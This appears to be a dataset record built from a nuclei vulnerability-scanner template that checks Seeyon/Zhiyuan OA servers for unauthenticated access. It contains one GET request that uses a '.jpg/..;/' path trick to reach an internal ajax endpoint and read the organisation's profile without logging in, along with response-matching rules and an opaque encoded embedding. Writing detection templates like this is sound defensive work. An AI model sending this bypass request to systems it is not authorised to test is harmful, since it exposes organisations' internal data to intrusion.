# Slot: c6c05b0bcace2dd3
## Domain
security/nuclei/low

## Invariant
Zhiyuan Oa Unauthorized

## Context
tags: seeyon, unauth, zhiyuan, misconfig, vuln
cwe: 
provenance: nuclei-templates/http/misconfiguration/zhiyuan-oa-unauthorized.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/seeyon/personalBind.do.jpg/..;/ajax.do?method=ajaxAction&managerName=mMOneProfileManager&managerMethod=getOAProfile']

## Gate
- word part=body values=['serverIdentifier', 'companyName'] cond=and
- word part=header values=['application/json'] cond=or
- status part=body values=[200] cond=or

## Embedding
8/X2/B/l9gDi9RzpGA4LBOoKAfoN7w0C+RH19QfM9fH1/g7/9fz6Aw4C9vcQ+wYWDQoSEvUWHQUfFPQP9hHTAQbxC+UJ/Qz7+BwGEAj96v77EvjyAvjzDgz+/Pkb/usFE/vlfvkJ+/sRCfbw/Q0J/QzeCukQ/v8C+PcaDfL/9hYFFf0NAfcCEgn5EPz8/PTx+gvzFgH4AhL19gX1FRL6Dgr29SQJ4/8LBfb5B/nqA+oPA/ccAvH2CQP75/j3CdoB5gf49gQDAdgyGPIB4vgE7/0M7Qf1De8F+wMZ9wIC5oH27PHo7fj39wQUKAHc9xQJAgML9/nz7vT/JRL57A0GBuYQEPUOIQoBAPrgGfbsBRIVBRQBIQcB7RH9BBQTB+4L//n5F+//Ivv+FA727PsS+P8A9fka9QMeBvwDDfAc65cBEhf1/Sjd4A7/BPHl/w8REf8JEAw8/PMA/AoA+Pb5Cwj+Cf4BBfri/90HDvX2DBX5C/j9FwAdD9337A7/BPTr

## Metadata
- source: marked
- severity: low
